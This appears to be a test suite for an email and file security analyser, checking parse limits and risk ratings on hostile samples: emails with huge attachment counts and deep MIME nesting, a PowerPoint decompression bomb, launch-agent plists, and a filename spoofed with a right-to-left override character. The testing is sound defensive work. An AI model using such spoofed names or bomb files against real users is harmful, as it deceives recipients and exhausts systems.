  const shallow = emlParse(ctx, B.emlMimeDepthClean(31, leaf));
  assert.deepEqual(shallow.names, ['deep.ps1']);
  assert.deepEqual(shallow.limits, []);
  const deeper = emlParse(ctx, B.emlMimeDepthClean(40, leaf));
  assert.deepEqual(deeper.names, []);
  assert.deepEqual(deeper.read.deep, 1);
  assert.match(deeper.limits[0], /^its MIME parts nest more than 32 levels deep; 1 multipart body past that depth was not opened$/);
});

test('eml: a hundred thousand attachments: 2,000 listed, MAX_ENTRIES parts read in full, the rest read for their names, counted', () => {
  const ctx = emlCtx();
  const r = emlParse(ctx, B.emlAttachments(100_000));
  assert.equal(r.names.length, 2_000);
  assert.equal(r.read.membersNotListed, 98_000);
  assert.equal(r.read.notListed, 90_000);
  // Every name was checked: a .ps1 is a script, so each one rates.
  assert.equal(r.read.risky, 98_000);
  assert.deepEqual(r.limits, ['attachments are listed up to 2,000; 98,000 more were not listed or analysed; 98,000 of them are rated by name',
    'MIME parts are read in full up to 10,000; 90,000 more were read only for the names of their attachments']);
  const at = emlParse(ctx, B.emlAttachments(2_000));
  assert.deepEqual(at.limits, []);
  assert.equal(at.names.length, 2_000);
});

test('eml: an attachment past the listing caps is still rated by its name', () => {
  const ctx = emlCtx();
  for (const [n, kind] of [[2_000, 'files'], [2_000, 'tnef'], [10_000, 'parts'], [10_000, 'nested']]) {
    const r = run(ctx, `(() => { const e = new EmlRenderer()._parse(new TextDecoder().decode(buf));
      return { listed: e.attachments.length, risky: e.riskyNotListed, read: e.read, limits: EmlRenderer.readLimits(e) }; })()`,
      { buf: new Uint8Array(B.emlCapThenProgram(n, 'update.exe', kind)) });
    assert.deepEqual(r.risky, [{ filename: 'update.exe', unlisted: true }], kind);
    assert.match(r.limits.join(), /1 of them is rated by name/, kind);
  }
  // Text that reverses its direction, past the cap.
  const bidi = run(ctx, `new EmlRenderer()._parse(new TextDecoder().decode(buf)).riskyNotListed`,
    { buf: new Uint8Array(B.emlCapThenProgram(2_000, 'invoice\u202Efdp.txt')) });
  assert.equal(bidi.length, 1);
  // A name that rates nothing is counted, not kept.
  const plain = run(ctx, `new EmlRenderer()._parse(new TextDecoder().decode(buf)).riskyNotListed`,
    { buf: new Uint8Array(B.emlCapThenProgram(2_000, 'notes.txt')) });
  assert.deepEqual(plain, []);
});

test('eml: rows for names past the listing cap stop where the rows about names reach EML_MAX_MEMBERS; the tier holds', async () => {
  const ctx = emlCtx();
  const analyse = (bytes) => vm.runInContext(`(async () => { const f = await new EmlRenderer().analyzeForSecurity(buf.buffer);
    return JSON.stringify({ risk: f.risk, att: f.externalRefs.filter(r => r.type === IOC.ATTACHMENT).length,
      noted: f.externalRefs.filter(r => r.type === IOC.ATTACHMENT && /Not listed/.test(r.note || '')).length }); })()`,
  Object.assign(ctx, { buf: new Uint8Array(bytes), IOC: vm.runInContext('IOC', ctx) }), { timeout: LIMIT_MS });
  // 5,000 scripts: 2,000 listed, 3,000 rated by name with no row of their own.
  const many = JSON.parse(await analyse(B.emlAttachments(5_000)));
  assert.deepEqual(many, { risk: 'high', att: 2_000, noted: 0 });
  // 2,000 text files, then a program: its row says it was not listed.
  const one = JSON.parse(await analyse(B.emlCapThenProgram(2_000, 'update.exe')));
  assert.deepEqual(one, { risk: 'high', att: 1, noted: 1 });
});

test('eml: attachments are kept within INNER_MAX_BYTES decoded; past it listed, not decoded', () => {
  const ctx = emlCtx();
  const r = run(ctx, `(() => {
    const e = new EmlRenderer();
    const read = { parts: 0, notListed: 0, deep: 0, decoded: PARSER_LIMITS.INNER_MAX_BYTES - 10, notDecoded: 0 };
    const a = e._decodeWithin('QUJDREVGRw==', 'base64', read);   // 7 bytes: fits
    const b = e._decodeWithin('QUJDREVGRw==', 'base64', read);   // 7 more: does not
    read.decoded = PARSER_LIMITS.INNER_MAX_BYTES;
    const c = e._decodeWithin('x', '', read);
    return { a: a && a.length, b, c, read, limits: EmlRenderer.readLimits({ read }) };
  })()`);
  assert.equal(r.a, 7);
  assert.equal(r.b, null);
  assert.equal(r.c, null);
  assert.equal(r.read.notDecoded, 2);
  assert.match(r.limits.join(), /attachments are decoded up to 192 MiB in all; 2 more are listed but not decoded/);
});

test('eml: cut at every byte, the walk ends', () => {
  const ctx = emlCtx();
  const leaf = 'Content-Type: application/octet-stream; name="a.bin"\r\nContent-Disposition: attachment; filename="a.bin"\r\nContent-Transfer-Encoding: base64\r\n\r\nQUJD\r\n';
  const whole = B.emlMimeDepthClean(5, leaf);
  for (let n = 0; n <= whole.length; n++) emlParse(ctx, whole.subarray(0, n));
});

// ── The Node build: each report says what was not read ───────────────────────

const BUNDLE = path.join(REPO, 'dist', 'loupe-mcp.js');
let L, an, tmp, roots;
test.before(() => {
  assert.ok(fs.existsSync(BUNDLE), 'dist/loupe-mcp.js is missing: python3 scripts/build.py --node');
  L = require(BUNDLE);
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'loupe-reader-counts-'));
  roots = L.LoupeFiles.makeRoots([tmp]);
  an = L.LoupeAnalyser.create({ timeoutMs: 60_000, memoryMb: 1024 });
});
test.after(async () => {
  if (an) await an.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

async function report(bytes, name) {
  const file = path.join(tmp, name);
  fs.writeFileSync(file, bytes);
  try {
    const t0 = Date.now();
    const { entry } = await an.open(L.LoupeFiles.locate(roots, file), { roots, refresh: true });
    const ms = Date.now() - t0;
    const said = [];
    const walk = (n) => {
      for (const d of n.detections || []) if (d.category === 'incomplete') said.push(`${d.severity} ${d.text || d.label || ''}`);
      (n.children || []).forEach(walk);
    };
    walk(entry.report.root);
    return { ms, tier: entry.report.root.severity, said: said.join('\n') };
  } finally {
    fs.rmSync(file, { force: true });
  }
}

test('Node build: the hostile cases report in seconds and say what was not read', async () => {
  const cases = [
    ['settings.reg', B.regKeys(100_000), /info .*the registry file was listed only in part.*98,000 more keys not listed/],
    ['Info.plist', B.bplistArrayLying(100), /medium .*the property list is damaged: part of it was not read/],
    ['shared.plist', B.bplistSharedRefs(30), /info .*the property list was read only in part.*named again by reference/],
    ['message.eml', B.emlMimeDepth(100_000), /info .*the message was read only in part.*nest more than 32 levels deep/],
    ['attachments.eml', B.emlAttachments(100_000), /info .*the message was read only in part.*98,000 more were not listed or analysed.*90,000 more were read only for the names/],
    ['holder.zip', B.zipStored([['Info.plist', B.bplistSharedRefs(30)]]), /info .*the property list was read only in part/],
    ['slides.ppt', B.pptBackwardsRecord(), null],
  ];
  for (const [name, bytes, said] of cases) {
    const r = await report(bytes, name);
    assert.ok(r.ms < 60_000, `${name}: ${r.ms} ms`);
    if (said) assert.match(r.said, said, `${name}: ${r.said}`);
  }
});

test('Node build: a cap on what is listed never lowers the tier; damage and stops are said', async () => {
  const datakey = B.bplistDataKey(65536, 3000);
  const cases = [
    // [name, bytes, tier, what the report says was not read (or null)]
    ['after-2000.eml', B.emlCapThenProgram(2_000, 'update.exe'), 'high', /info .*1 of them is rated by name/],
    ['after-2000-tnef.eml', B.emlCapThenProgram(2_000, 'update.exe', 'tnef'), 'high', /info .*1 of them is rated by name/],
    ['after-10000-parts.eml', B.emlCapThenProgram(10_000, 'update.exe', 'parts'), 'high', /info .*read only for the names of their attachments/],
    ['agent-refs3.plist', B.bplistLaunchAgent(3, 1), 'critical', null],
    ['agent-refs5.plist', B.bplistLaunchAgent(5, 1), 'critical', null],
    ['agent-refs7.plist', B.bplistLaunchAgent(7, 1), 'critical', null],
    ['agent-offsets6.plist', B.bplistLaunchAgent(1, 6), 'critical', null],
    ['agent-top.plist', B.bplistLaunchAgent(1, 1, { top: 10 }), 'medium', /medium .*its top object is number 10/],
    ['agent-none.plist', B.bplistLaunchAgent(1, 1, { count: 0 }), 'medium', /medium .*it holds no objects/],
    ['bad-refs.plist', B.bplistBadRefs(100_000), 'medium', /medium .*100,000 references name objects past the 2 of its offset table/],
    ['datakey.plist', datakey, 'low', null],
    ['datakey.zip', B.zipStored([['prefs.plist', datakey]]), 'low', null],
    ['datakey.eml', B.emlAttaching('prefs.plist', datakey), 'low', null],
    ['bomb.ppt', B.pptZlibBomb(5, 40), 'medium', /medium .*embedded objects of the presentation were not read/],
    ['past-stream.ppt', B.pptRecordPastStream(), 'low', /info .*a record runs past the end of its PowerPoint Document stream/],
  ];
  for (const [name, bytes, tier, said] of cases) {
    const r = await report(bytes, name);
    assert.ok(r.ms < 10_000, `${name}: ${r.ms} ms`);
    assert.equal(r.tier, tier, `${name}: ${r.tier} (${r.said})`);
    if (said) assert.match(r.said, said, `${name}: ${r.said}`);
  }
});
